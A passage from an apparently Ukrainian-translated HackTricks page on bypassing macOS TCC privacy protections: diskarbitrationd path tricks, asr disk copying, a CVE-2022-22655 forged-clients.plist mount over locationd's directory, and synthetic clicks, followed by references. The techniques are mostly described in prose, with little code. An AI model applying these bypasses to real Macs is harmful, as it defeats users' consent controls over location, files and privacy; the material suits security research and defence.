Функція `DADiskMountWithArgumentsCommon` із загальнодоступного фреймворку `DiskArbitration` виконувала перевірки безпеки. Однак їх можна було обійти, викликавши безпосередньо `diskarbitrationd`, а отже, використавши елементи `../` у шляху та символічні посилання.

Це дозволяло зловмиснику монтувати довільні томи в будь-якому місці, зокрема поверх бази даних TCC, завдяки ентайтлменту `com.apple.private.security.storage-exempt.heritable` процесу `diskarbitrationd`.

### <span class="translation-source-anchor" id="asr"></span>автоматичне розпізнавання мовлення

Інструмент **`/usr/sbin/asr`** давав змогу копіювати весь диск і монтувати його в іншому місці, обходячи захист TCC.

### <span class="translation-source-anchor" id="cve-2022-22655---location-services"></span>CVE-2022-22655 — Служби геолокації

Служби геолокації **не** зберігаються в базі даних TCC, як інші служби. Ними керує `locationd`, який веде власний список дозволів у файлі **`/var/db/locationd/clients.plist`**:<sup>[[4]](#references)</sup>

```bash
# Requires FDA to read
sudo plutil -p /var/db/locationd/clients.plist | head -40
```

Кожен запис прив’язаний до клієнта (ідентифікатора пакета або шляху до виконуваного файла) і містить такі поля, як `Authorized`, `BundleId`, `Executable` та `Registered`.<sup>[[4]](#references)</sup>

Сам файл `clients.plist` захищений Sandbox/TCC, і його не можна редагувати навіть із правами root, — але **каталог `/var/db/locationd/` не був захищений від монтування**. Тож зловмисник із правами root міг створити образ диска з власним файлом `clients.plist` (позначивши свій бінарний файл як `Authorized`), змонтувати його поверх каталогу й перезапустити `locationd`, щоб підроблений список дозволів набув чинності.<sup>[[3]](#references)</sup>

> [!TIP]
> Це той самий принцип, що й у наведених вище способах обходу TCC за допомогою `hdiutil`/`mount`: захищено *файл* , але не *каталог, у якому він міститься* , тож замість файла підмінюють увесь каталог.

## <span class="translation-source-anchor" id="by-startup-apps"></span>За допомогою програм запуску


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

## <span class="translation-source-anchor" id="by-grep"></span>За допомогою grep

У деяких випадках файли зберігатимуть конфіденційну інформацію, як-от електронні адреси, номери телефонів, повідомлення тощо, у незахищених місцях (що в Apple вважається вразливістю).

<figure><img src="../../../../../images/image (474).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="synthetic-clicks"></span>Синтетичні натискання

Тепер це вже не працює, але [**раніше працювало**](https://twitter.com/noarfromspace/status/639125916233416704/photo/1)**:**

<figure><img src="../../../../../images/image (29).png" alt=""><figcaption></figcaption></figure>

Ще один спосіб із використанням [**подій CoreGraphics**](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf):<sup>[[17]](#references)</sup>

<figure><img src="../../../../../images/image (30).png" alt="" width="563"><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [CVE-2020–9934: Обхід системи Transparency, Consent, and Control (TCC) у macOS](https://medium.com/@mattshockl/cve-2020-9934-bypassing-the-os-x-transparency-consent-and-control-tcc-framework-for-4e14806f1de8)
- [2] [Обхід засобів захисту приватності користувачів TCC у macOS — випадково й навмисно](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [3] [CVE-2022-22655 — обхід служб геолокації TCC (оригінальний звіт)](https://theevilbit.github.io/posts/cve-2022-22655/)
- [4] [Де у світі Кармен Сандієго: зловживання службами геолокації в macOS](https://slyd0g.medium.com/where-in-the-world-is-carmen-sandiego-abusing-location-services-on-macos-10e9f4eefb71)
- [5] [Jamf Threat Labs — CVE-2024-44131: обхід TCC викрадає дані з iCloud](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/)
- [6] [SQLite — `test_sqllog.c` (змінні середовища SQLITE_ENABLE_SQLLOG)](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)
- [7] [Apple — дозвіл на використання змінних середовища DYLD](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables)
- [8] [The Eclectic Light Company — Нотаріальне засвідчення: hardened runtime](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/)
- [9] [У шкідливій програмі XCSSET виявлено обхід TCC нульового дня](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/)
- [10] [OBTS v5.0: «Що відбувається на вашому Mac, залишається в iCloud від Apple?!» — Войцех Регула](https://www.youtube.com/watch?v=_6e2LhmxVc0)
- [11] [Нова вразливість macOS «powerdir» може призвести до несанкціонованого доступу до даних користувачів](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/)
- [12] [Зміна домашнього каталогу та обхід TCC, або CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [13] [Відтворення музики та обхід TCC, або CVE-2020-29621](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/)
- [14] [Як пограбувати (вогняну) лисицю](https://wojciechregula.blog/post/how-to-rob-a-firefox/)
- [15] [CVE-2023-26818 — обхід TCC за допомогою Telegram у macOS](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)
- [16] [Kandji — виявлення вразливостей Apple: аудит diskarbitrationd і storagekitd, частина 2](https://www.kandji.io/blog/macos-audit-story-part2)
- [17] [Patrick Wardle — Objective by the Sea v2.0: синтетичні кліки та перехоплювачі подій CoreGraphics](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf)
- [18] [breakpointHQ/TCC-ClickJacking — підтвердження концепції](https://github.com/breakpointHQ/TCC-ClickJacking)
- [19] [Stack Overflow — встановлення змінних середовища в OS X](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686)
- [20] [theevilbit — CVE-2020-9771: обхід TCC і підвищення привілеїв за допомогою mount_apfs](https://theevilbit.github.io/posts/cve_2020_9771/)
- [21] [theevilbit — CVE-2021-30808: обхід TCC через монтування поверх бази даних TCC](https://theevilbit.github.io/posts/cve-2021-30808/)
- [22] [Понад 20 способів обійти механізми захисту конфіденційності macOS](https://www.youtube.com/watch?v=W9GxnP8c8FU)
- [23] [Переконлива перемога над TCC — понад 20 НОВИХ способів обійти механізми захисту конфіденційності macOS](https://www.youtube.com/watch?v=a9hsxPdRxsY)
- [24] [Від Spotlight до Apple Intelligence — використання 0-day для викрадення даних, на яких ґрунтується ШІ macOS](https://objective-see.org/blog/blog_0x81.html)
{{#include ../../../../../banners/hacktricks-training.md}}
